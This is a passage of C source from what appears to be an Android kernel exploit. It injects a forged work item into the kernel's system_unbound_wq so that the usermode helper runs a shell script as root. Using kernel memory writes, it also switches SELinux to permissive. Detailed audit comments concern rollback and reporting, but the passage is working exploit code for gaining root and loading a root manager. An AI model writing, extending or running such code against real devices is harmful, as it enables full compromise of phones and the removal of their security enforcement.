   * paid for repeatedly. Zero-init costs nothing and removes the argument.
   */
  int linked = 0;
  int selinux_dropped = 0;
  uintptr_t worklist = 0;
  uintptr_t fake_entry = 0;
  uintptr_t pwq = 0;
  uintptr_t inflight_addr = 0;
  uint32_t nr_active = 0;
  uint32_t refcnt = 0;
  uint32_t nr_inflight = 0;
  uintptr_t selinux_addr = 0;
  uint8_t selinux_orig = 1;

  /*
   * AUDIT P-1 (round 4, 2026-12-12): pr_error() expands to printf + exit(-1)
   * and never returns. install_umh_root() is ONLY reachable from
   * install_child_root() <- try_cfi_stage(), i.e. with *ashmem_misc.fops
   * already pointing at the sprayed page. Exiting from here therefore skips
   * BOTH rollback owners:
   *
   *   - this function's own fail_unlink (worklist unlink + pwq counters +
   *     SELinux restore + root-script unlink), and
   *   - try_cfi_stage()'s `fail:` block, the only other place that writes the
   *     real file_operations table back.
   *
   * Result: the process dies with the kernel still pointing at a page that is
   * about to be recycled -> the next open("/dev/ashmem") walks a freed table
   * -> PANIC_ON_OOPS. Same class as the round-1 dangling-fops bug and the
   * round-3 N-1 finding; round 3 fixed 6 of the 11 pr_error()s here and left
   * these 5, because it only counted the emits ("5 -> 4") without asking
   * whether the remaining 4 were inside the dirty window. They are.
   */
  if (!kaslr_done) {
    pr_warning("【失败 UMH】kaslr_done=0 — cannot resolve workqueue addrs "
               "（不走 exit，交给回滚）\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  wq_image = kaslr_base + SYSTEM_UNBOUND_WQ_OFF;

  /*
   * AUDIT C-3 (2026-12-05): SELinux is dropped to permissive only AFTER every
   * pre-flight validation has passed. The old code wrote enforcing=0 as step
   * 1 and then had six bare `return 0` paths that never restored it — a
   * failed UMH injection therefore left the device permanently permissive
   * with no log line saying so.
   *
   * We also read the original value first: restoring a hard-coded 1 would
   * flip a device the operator had deliberately set permissive.
   *
   * AUDIT H-0 (round 2): the read must happen BEFORE the script is written and
   * before we drop the flag, because that value is injected into the script as
   * its restore target (the script can no longer read it itself).
   */
  /* selinux_addr/selinux_orig are declared at the top (AUDIT P-1 round 4) so
   * that the early-failure paths can reach fail_unlink without skipping their
   * initialisation. */
  selinux_addr = data_addr(SELINUX_ENFORCING);
  selinux_orig = 1;
  if (kernel_read_data(fd, selinux_addr, &selinux_orig, sizeof(selinux_orig)) !=
      (ssize_t)sizeof(selinux_orig)) {
    /*
     * AUDIT P-1 (round 4): no SELinux value was recorded, so we cannot drop or
     * restore the flag — but we MUST still tear down whatever this run set up
     * (nothing yet here) and let try_cfi_stage() restore the fops table.
     * selinux_dropped is still 0, so fail_unlink skips the restore entirely.
     */
    pr_warning("【失败 UMH】selinux 原值读取失败 — 无法安全恢复，放弃注入"
               "（不走 exit，交给回滚）\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }
  pr_info("umh: selinux_before=%u\n", selinux_orig);
  fsync(STDERR_FILENO);

  /*
   * AUDIT H-2 remain (round 3, 2026-12-06): reset the shared status file HERE
   * — before the root script exists and long before the work item is queued.
   * Every writer (this process's watcher, the UMH root script) appends after
   * this point, so nothing of this run's is lost. See the helper's comment for
   * why resetting later destroyed the script's verdict lines.
   */
  (void)ghostlock_sf_status_reset();

  /*
   * AUDIT H-0b (round 2): a failed script write must abort the injection. The
   * old code ignored it and still linked a work item pointing at that path, so
   * a shell-uid process that won the unlink/open race could get ITS file run
   * as root by the kernel.
   */
  if (!write_root_script(selinux_orig)) {
    /*
     * AUDIT P-1 (round 4): this one was already a pr_warning, but it still
     * `return 0`ed instead of taking fail_unlink. Nothing is linked and SELinux
     * is untouched here, so the only rollback action that applies is the script
     * unlink — going through fail_unlink keeps the teardown in ONE place, which
     * is the whole point of the round-3/4 discipline.
     */
    pr_warning("【失败 UMH】root 脚本写入失败 — 拒绝注入（否则可能执行他人文件）"
               "（交给回滚）\n");
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* 2. Traverse: system_unbound_wq -> wq -> dfl_pwq -> pool */
  uintptr_t wq = umh_read64(fd, wq_image);
  pwq = umh_read64(fd, wq + WQ_DFL_PWQ_OFF);
  uintptr_t pool = umh_read64(fd, pwq + PWQ_POOL_OFF);
  uintptr_t pwq_wq = umh_read64(fd, pwq + PWQ_WQ_OFF);

  if (!is_direct_ptr(wq) || !is_direct_ptr(pwq) || !is_direct_ptr(pool) ||
      pwq_wq != wq) {
    /*
     * AUDIT P-1 (round 4): nothing was linked and SELinux was not dropped yet,
     * so fail_unlink's worklist/counter/SELinux work all short-circuit; what it
     * DOES do is unlink the root script created above, and — more importantly —
     * it returns 0 so try_cfi_stage() restores the real fops table instead of
     * the process exiting with the fake one installed.
     */
    pr_warning("【失败 UMH】workqueue 遍历校验失败 wq_slot=%016zx wq=%016zx "
               "pwq=%016zx pool=%016zx pwq_wq=%016zx（不走 exit，交给回滚）\n",
               (size_t)wq_image, (size_t)wq, (size_t)pwq, (size_t)pool,
               (size_t)pwq_wq);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }
  pr_info("umh: wq=%016zx pwq=%016zx pool=%016zx\n", (size_t)wq,
          (size_t)pwq, (size_t)pool);
  fsync(STDERR_FILENO);

  /* 3. Wait for pool worklist empty and idle workers available */
  worklist = pool + POOL_WORKLIST_OFF;
  uint64_t list_next = 0, list_prev = 0;
  uint32_t nr_idle = 0;

  for (int i = 0; i < 200; i++) {
    list_next = umh_read64(fd, worklist);
    list_prev = umh_read64(fd, worklist + sizeof(uint64_t));
    nr_idle = umh_read32(fd, pool + POOL_NR_IDLE_OFF);
    if (list_next == worklist && list_prev == worklist && nr_idle > 0) {
      break;
    }
    usleep(1000);
  }

  if (list_next != worklist || list_prev != worklist || nr_idle == 0) {
    /*
     * AUDIT P-1 (round 4): "pool busy" is a REAL runtime condition (no idle
     * worker after 200 ms of polling under load), not a defensive assert — it
     * is the same class as the round-3 `completion 超时` site that WAS fixed
     * while this one was missed. Still nothing linked / SELinux untouched, so
     * fail_unlink only unlinks the root script; the important part is that the
     * caller gets 0 and restores the fops table.
     */
    pr_warning("【失败 UMH】worker pool 忙（无空闲 worker） "
               "list=%016llx/%016llx head=%016zx idle=%u（不走 exit，交给回滚）\n",
               (unsigned long long)list_next, (unsigned long long)list_prev,
               (size_t)worklist, nr_idle);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* Validate pwq state. `refcnt`/`nr_active` are hoisted to the top (P-1)
   * because fail_unlink's counter rollback reads them. */
  uint32_t color = umh_read32(fd, pwq + PWQ_WORK_COLOR_OFF);
  refcnt = umh_read32(fd, pwq + PWQ_REFCNT_OFF);
  nr_active = umh_read32(fd, pwq + PWQ_NR_ACTIVE_OFF);
  uint32_t max_active = umh_read32(fd, pwq + PWQ_MAX_ACTIVE_OFF);

  if (color >= 16 || refcnt == 0 || nr_active >= max_active) {
    pr_warning("【失败 UMH】pwq 状态异常 color=%u refcnt=%u active=%u/%u"
               "（不走 exit，交给回滚）\n", color, refcnt,
               nr_active, max_active);
    fsync(STDERR_FILENO);
    goto fail_unlink;
  }

  /* 4. Build fake subprocess_info + completion + umh_data on kernel page */
  uintptr_t fake_work_addr = page_base + UMH_WORK_OFF;
  uintptr_t umh_data_addr = page_base + UMH_DATA_OFF;

  struct umh_kernel_data umh_data;
  memset(&umh_data, 0, sizeof(umh_data));

  snprintf(umh_data.sh_path, sizeof(umh_data.sh_path), "/system/bin/sh");
  snprintf(umh_data.sh_argv0, sizeof(umh_data.sh_argv0), "sh");
  snprintf(umh_data.script_path, sizeof(umh_data.script_path), "%s",
           UMH_SCRIPT_PATH);

  uintptr_t completion_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, completion);
  uintptr_t wait_list_addr =
      completion_addr + offsetof(struct umh_completion, next);
  uintptr_t sh_path_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, sh_path);
  uintptr_t sh_argv0_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, sh_argv0);
  uintptr_t script_path_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, script_path);
  uintptr_t argv_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, argv);
  uintptr_t envp_addr =
      umh_data_addr + offsetof(struct umh_kernel_data, envp);

  /* Self-referencing wait list (empty completion) */
  umh_data.completion.next = wait_list_addr;
  umh_data.completion.prev = wait_list_addr;

  /* argv = { "sh", script_path, NULL } */
  umh_data.argv[0] = sh_argv0_addr;
  umh_data.argv[1] = script_path_addr;
  umh_data.argv[2] = 0;
  umh_data.argv[3] = 0;
  umh_data.envp[0] = 0;

  /* Build fake work_struct inside subprocess_info.
   * inflight_addr / nr_inflight / fake_entry are hoisted to the top (AUDIT P-1
   * round 4) because fail_unlink's counter rollback reads them. */
  uint64_t umh_work_func = kaslr_base + CALL_UMH_EXEC_WORK_OFF;
  inflight_addr = pwq + PWQ_NR_IN_FLIGHT_OFF + color * sizeof(uint32_t);
  nr_inflight = umh_read32(fd, inflight_addr);
  fake_entry = fake_work_addr + WORK_ENTRY_OFF;
  uint64_t work_data = pwq | ((uint64_t)color << 4) | 5;

  struct umh_subprocess_info fake;
  memset(&fake, 0, sizeof(fake));
  memcpy(fake.work + WORK_DATA_OFF, &work_data, sizeof(work_data));
  memcpy(fake.work + WORK_ENTRY_OFF, &worklist, sizeof(worklist));
  memcpy(fake.work + WORK_ENTRY_OFF + sizeof(uint64_t), &worklist,
         sizeof(worklist));
  memcpy(fake.work + WORK_FUNC_OFF, &umh_work_func, sizeof(umh_work_func));
  fake.complete = completion_addr;
  fake.path = sh_path_addr;
  fake.argv = argv_addr;
  fake.envp = envp_addr;

  /* Write structures to kernel page (physmap → pipe) */
  int data_ok = umh_write_data(fd, umh_data_addr, &umh_data, sizeof(umh_data));
  int work_ok =
      umh_write_data(fd, fake_work_addr, &fake, sizeof(fake));

  /* Link the fake work_struct into pool worklist (step 5).
   *
   * AUDIT C-2 (2026-12-05): link LAST and remember it, so every subsequent
   * failure can unlink. The old code linked here and then returned 0 on
   * several later paths without ever unlinking, leaving a node on
   * system_unbound_wq's worklist that pointed at a page we no longer own —
   * the worker would eventually pick it up and either re-run the root script
   * at an arbitrary time or parse recycled memory as a subprocess_info.
   *
   * (Linking without pool->lock is inherent to this primitive; keeping the
   * window as short as possible and unlinking on failure is the mitigation.)
   */
  int lp_ok = umh_write64(fd, worklist + sizeof(uint64_t), fake_entry);
  int ln_ok = lp_ok && umh_write64(fd, worklist, fake_entry);
  linked = ln_ok ? 1 : 0; /* `linked` is hoisted to the top (AUDIT P-1) */

  /*
   * Restore the worklist to empty. Called on every failure path after a
   * successful link. Best-effort: if this fails the caller must not reuse
   * the page.
   */
  /* Now (and only now) drop SELinux, immediately before handing control to
   * the kernel. Everything that could fail cheaply has already passed. */
  uint8_t permissive = 0;
  int sel_ok =
      kernel_write_data(fd, selinux_addr, &permissive, sizeof(permissive)) ==
      (ssize_t)sizeof(permissive);
  selinux_dropped = sel_ok;
  if (!sel_ok) {
    /*
     * AUDIT N-1 (round 3, 2026-12-06): pr_error() is `printf + exit(-1)` and
     * never returns, so this used to exit BEFORE fail_unlink could unlink the
     * fake work from pool->worklist. The node points at a page we abandon, and
     * a worker that picks it up later runs container_of() on recycled memory
     * (same class as the round-1 dangling fops bug). Warn and fall through so
     * fail_unlink does its job.
     */
    pr_warning("【失败 UMH】selinux 写失败 — 回滚 work 注入\n");
  } else {
    pr_info("umh: selinux permissive (was %u)\n", selinux_orig);
  }
  fsync(STDERR_FILENO);

  /* 6. Increment workqueue counters */
  int ctr_ok = sel_ok &&
               umh_write32(fd, inflight_addr, nr_inflight + 1) &&
               umh_write32(fd, pwq + PWQ_NR_ACTIVE_OFF, nr_active + 1) &&
               umh_write32(fd, pwq + PWQ_REFCNT_OFF, refcnt + 1);

  pr_info("umh: queued wq=%016zx pwq=%016zx pool=%016zx work=%016zx "
          "entry=%016zx color=%u counters=%u/%u/%u writes=%d/%d/%d/%d/%d\n",
          (size_t)wq, (size_t)pwq, (size_t)pool, (size_t)fake_work_addr,
          (size_t)fake_entry, color, nr_inflight, nr_active, refcnt, data_ok,
          work_ok, ctr_ok, lp_ok, ln_ok);
  fsync(STDERR_FILENO);

  if (!data_ok || !work_ok || !ctr_ok || !ln_ok) {
    goto fail_unlink;
  }

  /* 7 + 8. Wake workers via PTY, poll completion flag */
  uint32_t complete_done = 0;
  int wake_ok = 0;

  for (int i = 0; i < 8 && !complete_done; i++) {
    wake_ok |= wake_system_unbound();
    for (int j = 0; j < 250; j++) {
      complete_done = umh_read32(fd, completion_addr);
      if (complete_done) {
        break;
      }
      usleep(1000);
    }
  }

  int32_t umh_retval = (int32_t)umh_read32(
      fd, fake_work_addr + offsetof(struct umh_subprocess_info, retval));

  pr_info("umh: result wake=%d complete=%u retval=%d\n", wake_ok,
          complete_done, umh_retval);
  fsync(STDERR_FILENO);

  /* 9. Success/failure */
  if (!complete_done) {
    /*
     * AUDIT N-1 (round 3, 2026-12-06): pr_error() exits, so this used to skip
     * fail_unlink entirely — leaving the fake work linked into
     * system_unbound_wq's pool worklist (pointing at a page we abandon),
     * the pwq counters bumped, and SELinux permissive. The `goto fail_unlink`
     * that followed was dead code (confirmed in the emitted assembly).
     * Warn, then actually take the rollback.
     */
    pr_warning("【失败 UMH】completion 超时 — 回滚 work 注入\n");
    goto fail_unlink;
  }
  if (umh_retval != 0) {
    pr_warning("【失败 UMH】内核 exec 失败 retval=%d — 回滚 work 注入\n",
               umh_retval);
    goto fail_unlink;
  }

  pr_success("ROOT 进程已启动\n");
  fsync(STDERR_FILENO);
  /*
   * AUDIT A-16 (round 25, 2026-12-12): everything up to here proves only that
   * the kernel forked `/system/bin/sh <script>` — `complete_done` is set and
   * `retval == 0` means execve succeeded, nothing more. It does NOT prove the
   * script ran, that KSU loaded, or that root exists. Printing "ROOT success"
   * on that basis is the "declare success on a weak signal" failure this
   * project documents as recurring (the status file's own history records runs
   * with zero "script RESULT" lines).
   *
   * So: give the script a short, bounded window to write its first line, then
   * report what actually happened. This is best-effort corroboration, not a
   * gate — the UMH pulse itself already succeeded at this point and reversing
   * the verdict would be worse than reporting it precisely. The caller sees
   * the truthfulness in the log; tools/start.sh still re-checks root
   * independently with `su -c true`.
   */
  {
    int seen_enter = 0;
    int seen_result = 0;
    for (int i = 0; i < 30; i++) { /* up to 3s, 100ms steps */
      if (umh_status_file_has("script enter")) {
        seen_enter = 1;
      }
      if (umh_status_file_has("script RESULT")) {
        seen_enter = 1;
        seen_result = 1;
        break;
      }
      if (seen_enter && i >= 10) {
        break; /* script is running; do not hold the caller for the whole run */
      }
      usleep(100000);
    }
    if (seen_result) {
      pr_success("UMH: script reported RESULT (ksu/enforce verdict on disk)\n");
    } else if (seen_enter) {
      pr_warning("UMH: script started but has not reported RESULT yet — "
                 "check %s for the ksu/enforce verdict\n", SWORDFISH_STATUS);
    } else {
      pr_warning("UMH: execve succeeded but the script wrote nothing to %s "
                 "within 3s — the root script may not have run. Verify with "
                 "'su -c id' before trusting this run.\n", SWORDFISH_STATUS);
    }
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT H-2b (round 3, 2026-12-06) — DO NOT unlink the script here.
   *
   * The script is left behind (its own `trap ... EXIT` never runs because the
   * UMH shell is SIGKILLed right after it launches ksud), and it lives in a
   * 0771 shell_data_file directory as a root-executable file. Tempting to rm
   * it from here — but that is a RACE: retval=0 only proves the kernel's
   * execve("/system/bin/sh") succeeded. The shell opens argv[1] (the script)
   * AFTER execve returns, so unlinking now can make that open() fail and the
   * whole root script would silently never run.
   *
   * Cleanup is therefore owned by the launcher (tools/start.sh removes
   * .ghostlock_root.sh at the end of every run, and GHOSTLOCK_CLEAN=1 does it
   * unconditionally). The exposure window is one run, not unbounded.
   */
  return 1;

fail_unlink:
  /*
   * AUDIT C-2 (2026-12-05): the worker may have already dequeued the node
   * (list_del_init in process_one_work), in which case our node's next/prev
   * were rewritten to self. Only restore the list head if it still points at
   * us; unconditionally forcing it empty would corrupt a list that other
   * kernel work has since re-linked into.
   */
  if (linked) {
    uint64_t cur_next = umh_read64(fd, worklist);
    uint64_t cur_prev = umh_read64(fd, worklist + sizeof(uint64_t));
    if (cur_next == fake_entry || cur_prev == fake_entry) {
      int u1 = umh_write64(fd, worklist + sizeof(uint64_t), worklist);
      int u2 = umh_write64(fd, worklist, worklist);
      if (u1 && u2) {
        pr_warning("umh: unlinked fake work after failure (page safe)\n");
        /* Counter rollback: they were only bumped for our node. */
        umh_write32(fd, pwq + PWQ_NR_ACTIVE_OFF, nr_active);
        umh_write32(fd, pwq + PWQ_REFCNT_OFF, refcnt);
        umh_write32(fd, inflight_addr, nr_inflight);
        linked = 0;
      } else {
        /*
         * AUDIT N-1 (round 3, 2026-12-06): must NOT exit here. We are inside
         * the rollback; exiting now would skip the SELinux restore below and
         * the script cleanup, i.e. make the failure worse than the one we are
         * recovering from. Report loudly and carry on.
         */
        pr_warning("umh: COULD NOT UNLINK fake work — page must not be "
                   "reused; continuing with SELinux restore\n");
      }
    } else {
      pr_info("umh: work already dequeued by worker (no unlink needed)\n");
      linked = 0;
    }
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT C-3 (2026-12-05): restore SELinux on every failure path. Only do
   * it when we actually dropped it, and only when we are confident the work
   * is no longer queued (otherwise the root script still needs permissive).
   */
  if (selinux_dropped) {
    if (linked) {
      pr_warning("umh: keeping selinux permissive — fake work may still be "
                 "queued and needs it\n");
    } else if (kernel_write_data(fd, selinux_addr, &selinux_orig,
                                 sizeof(selinux_orig)) ==
               (ssize_t)sizeof(selinux_orig)) {
      uint8_t chk = 0xff;
      kernel_read_data(fd, selinux_addr, &chk, sizeof(chk));
      pr_warning("umh: selinux restored to %u (readback=%u)\n", selinux_orig,
                 chk);
    } else {
      /*
       * AUDIT N-1 (round 3, 2026-12-06): was pr_error() -> exit(-1). We are in
       * the last step of the rollback; exiting can only lose the script cleanup
       * below and make the log harder to correlate. This IS severe, so the
       * message says so plainly.
       */
      pr_warning("umh: SELINUX RESTORE FAILED — device left permissive "
                 "(reboot to recover)\n");
    }
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT N-3 (round 3, 2026-12-06): the root script was created long before
   * this point but may never have been exec'd (data/work/counter writes failed,
   * or completion timed out). Its own `trap ... EXIT` only fires if the shell
   * actually ran, so a script left in shell_data_file is a standing
   * root-executable artifact in a 0771 directory.
   *
   * Safe to unlink HERE specifically because we are on the failure path: either
   * the work was never queued, or it was unlinked above, or the worker dequeued
   * it without a successful exec. We do NOT unlink on the success path — see
   * the long comment there (sh opens argv[1] AFTER execve returns).
   */
  if (unlink(UMH_SCRIPT_PATH) == 0) {
    pr_info("umh: root script removed after failed injection\n");
  }
  fsync(STDERR_FILENO);
  return 0;
}
